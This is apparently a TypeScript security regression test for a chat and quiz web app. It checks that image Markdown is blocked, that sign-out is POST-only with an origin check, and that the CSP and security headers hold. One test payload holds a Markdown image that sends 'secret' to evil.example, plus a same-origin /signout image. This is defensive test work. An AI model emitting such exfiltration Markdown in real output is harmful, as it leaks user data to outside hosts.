import assert from "node:assert/strict";
import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import remarkMath from "remark-math";
import rehypeKatex from "rehype-katex";
import { readFileSync } from "node:fs";
import { resolve } from "node:path";

const root = resolve(import.meta.dirname, "..");

// 1. Verify ChatMarkdown and QuizText configure disallowedElements={["img"]}
const chatMarkdownSource = readFileSync(
  resolve(root, "components/chat/ChatMarkdown.tsx"),
  "utf8",
);
const quizTextSource = readFileSync(
  resolve(root, "components/chat/QuizText.tsx"),
  "utf8",
);
const chatMessageListSource = readFileSync(
  resolve(root, "components/chat/ChatMessageList.tsx"),
  "utf8",
);

assert.match(
  chatMarkdownSource,
  /DISALLOWED_MARKDOWN_ELEMENTS\s*=\s*\[\s*"img"\s*\]/,
  "ChatMarkdown must define disallowed img element list",
);
const reactMarkdownMatches =
  chatMarkdownSource.match(/<ReactMarkdown\b/g)?.length ?? 0;
const disallowedPropMatches =
  chatMarkdownSource.match(
    /disallowedElements=\{DISALLOWED_MARKDOWN_ELEMENTS\}/g,
  )?.length ?? 0;
assert.ok(
  reactMarkdownMatches >= 2 && disallowedPropMatches === reactMarkdownMatches,
  `Every ReactMarkdown in ChatMarkdown.tsx must pass disallowedElements={DISALLOWED_MARKDOWN_ELEMENTS} (found ${disallowedPropMatches}/${reactMarkdownMatches})`,
);
assert.match(
  quizTextSource,
  /DISALLOWED_MARKDOWN_ELEMENTS\s*=\s*\[\s*"img"\s*\]/,
  "QuizText must define disallowed img element list",
);
const quizMarkdownMatches =
  quizTextSource.match(/<ReactMarkdown\b/g)?.length ?? 0;
const quizDisallowedMatches =
  quizTextSource.match(
    /disallowedElements=\{DISALLOWED_MARKDOWN_ELEMENTS\}/g,
  )?.length ?? 0;
assert.ok(
  quizMarkdownMatches >= 1 && quizDisallowedMatches === quizMarkdownMatches,
  `Every ReactMarkdown in QuizText.tsx must pass disallowedElements={DISALLOWED_MARKDOWN_ELEMENTS} (found ${quizDisallowedMatches}/${quizMarkdownMatches})`,
);
assert.doesNotMatch(
  chatMessageListSource,
  /<ReactMarkdown\b/,
  "ChatMessageList must delegate Markdown rendering to LazyChatMarkdown",
);

// 2. Verify ReactMarkdown with disallowedElements={["img"]} strips external and same-origin images
// while preserving surrounding text and KaTeX math.
const payload =
  "Summary before ![exfil](https://evil.example/a?q=secret) and ![out](/signout) and $t_{1/2} = \\frac{0.693}{k}$.";

const chatHtml = renderToStaticMarkup(
  React.createElement(
    ReactMarkdown,
    {
      remarkPlugins: [remarkGfm, remarkMath],
      rehypePlugins: [rehypeKatex],
      disallowedElements: ["img"],
    },
    payload,
  ),
);
assert.doesNotMatch(chatHtml, /<img\b/i, "ChatMarkdown config must not render <img>");
assert.doesNotMatch(chatHtml, /evil\.example/i, "External image URL must not appear in markup");
assert.doesNotMatch(chatHtml, /\/signout/i, "Same-origin signout image URL must not appear in markup");
assert.match(chatHtml, /Summary before/, "Surrounding text must remain rendered");
assert.match(chatHtml, /katex/, "KaTeX math must remain rendered");

const quizHtml = renderToStaticMarkup(
  React.createElement(
    ReactMarkdown,
    {
      remarkPlugins: [remarkMath],
      rehypePlugins: [rehypeKatex],
      disallowedElements: ["img"],
      components: {
        p: ({ children }: { children?: React.ReactNode }) =>
          React.createElement("span", null, children),
      },
    },
    payload,
  ),
);
assert.doesNotMatch(quizHtml, /<img\b/i, "QuizText config must not render <img>");
assert.doesNotMatch(quizHtml, /evil\.example/i, "External image URL must not appear in quiz markup");
assert.doesNotMatch(quizHtml, /\/signout/i, "Same-origin signout image URL must not appear in quiz markup");
assert.match(quizHtml, /katex/, "KaTeX math must remain rendered in quiz text");

// 3. Verify Shell.tsx renders a POST form with submit button for Sign out
const shellSource = readFileSync(
  resolve(root, "components/finals/Shell.tsx"),
  "utf8",
);
assert.match(
  shellSource,
  /<form[\s\S]*?method="post"[\s\S]*?action=\{accountSignOutPath\("\/"\)\}[\s\S]*?target="_top"[\s\S]*?<button\s+type="submit"\s+className="header-quiet-link">[\s\S]*?Sign out[\s\S]*?<\/button>[\s\S]*?<\/form>/,
  "Shell.tsx must render Sign out as a native POST form with button.header-quiet-link",
);

// 4. Verify app-wide CSP allows WASM for Tesseract OCR and pdf.js workers everywhere,
// without weakening other directives, and that stricter sign-in CSP stays intact.
const workerSource = readFileSync(resolve(root, "worker/index.ts"), "utf8");
const cspArrayMatch = workerSource.match(
  /const APP_CONTENT_SECURITY_POLICY = \[([\s\S]*?)\]\.join\("; "\);/,
);
assert.ok(cspArrayMatch, "worker/index.ts must define APP_CONTENT_SECURITY_POLICY");
const workerCspDirectives = [...cspArrayMatch[1].matchAll(/"([^"]+)"/g)].map(
  (match) => match[1],
);
const workerCsp = workerCspDirectives.join("; ");
const scriptSrc = workerCspDirectives.find((directive) =>
  directive.startsWith("script-src "),
);
assert.equal(
  scriptSrc,
  "script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval'",
  "APP_CONTENT_SECURITY_POLICY script-src must permit WASM while preserving 'self' and 'unsafe-inline'",
);
for (const directive of [
  "default-src 'self'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:",
  "font-src 'self' data:",
  "connect-src 'self'",
  "media-src 'self' blob:",
  "worker-src 'self' blob:",
  "object-src 'none'",
  "base-uri 'self'",
  "form-action 'self'",
  "frame-ancestors 'none'",
]) {
  assert.ok(
    workerCspDirectives.includes(directive),
    `APP_CONTENT_SECURITY_POLICY must retain directive: ${directive}`,
  );
}
assert.match(
  workerSource,
  /headers\.set\("Content-Security-Policy", APP_CONTENT_SECURITY_POLICY\)/,
  "withSecurityHeaders must apply APP_CONTENT_SECURITY_POLICY",
);
assert.doesNotMatch(
  workerSource,
  /function loginForm\(/,
  "worker/index.ts must delegate GET /signin to the App Router instead of inline loginForm HTML",
);
assert.match(
  workerSource,
  /pageHeaders\.set\("Cache-Control", "no-store"\)/,
  "GET /signin App Router response must enforce Cache-Control: no-store",
);

const staticHeadersSource = readFileSync(
  resolve(root, "public/_headers"),
  "utf8",
);
assert.match(
  staticHeadersSource,
  /^\/\*$/m,
  "public/_headers must apply security headers to all static assets",
);
const staticCspMatch = staticHeadersSource.match(
  /^\s*Content-Security-Policy:\s*(.+)$/m,
);
assert.ok(staticCspMatch, "public/_headers must set Content-Security-Policy");
assert.equal(
  staticCspMatch[1].trim(),
  workerCsp,
  "Static asset CSP (including worker script responses) must match the app CSP",
);
assert.match(
  staticHeadersSource,
  /^\s*X-Content-Type-Options:\s*nosniff$/m,
  "public/_headers must set X-Content-Type-Options",
);
assert.match(
  staticHeadersSource,
  /^\s*X-Frame-Options:\s*DENY$/m,
  "public/_headers must set X-Frame-Options",
);
assert.match(
  staticHeadersSource,
  /^\s*Referrer-Policy:\s*strict-origin-when-cross-origin$/m,
  "public/_headers must set Referrer-Policy",
);

// 5. Verify /signout is POST-only with strict same-origin validation before clearing cookies.
const signoutMethodGate = workerSource.indexOf(
  'if (request.method.toUpperCase() !== "POST")',
);
assert.ok(signoutMethodGate > 0, "worker must reject non-POST /signout requests");
const signoutOriginGate = workerSource.indexOf(
  'if (request.headers.get("origin") !== url.origin)',
  signoutMethodGate,
);
const signoutCookieClear = workerSource.indexOf(
  "sessionCookies(headers);",
  signoutOriginGate,
);
assert.ok(
  signoutOriginGate > signoutMethodGate,
  "/signout must validate Origin after rejecting non-POST methods",
);
assert.ok(
  signoutCookieClear > signoutOriginGate,
  "/signout must only clear cookies after POST + same-origin validation",
);
const signoutGateSource = workerSource.slice(signoutMethodGate, signoutCookieClear);
assert.match(signoutGateSource, /status: 405/, "/signout non-POST must return 405");
assert.match(signoutGateSource, /Allow: "POST"/, "/signout 405 must advertise Allow: POST");
assert.match(signoutGateSource, /status: 403/, "/signout origin mismatch must return 403");
assert.match(
  signoutGateSource,
  /"Cache-Control": "no-store"/,
  "/signout rejections must be uncacheable",
);

console.log(
  "All markdown image blocking, CSP/WASM, POST sign-out, and security header assertions passed.",
);
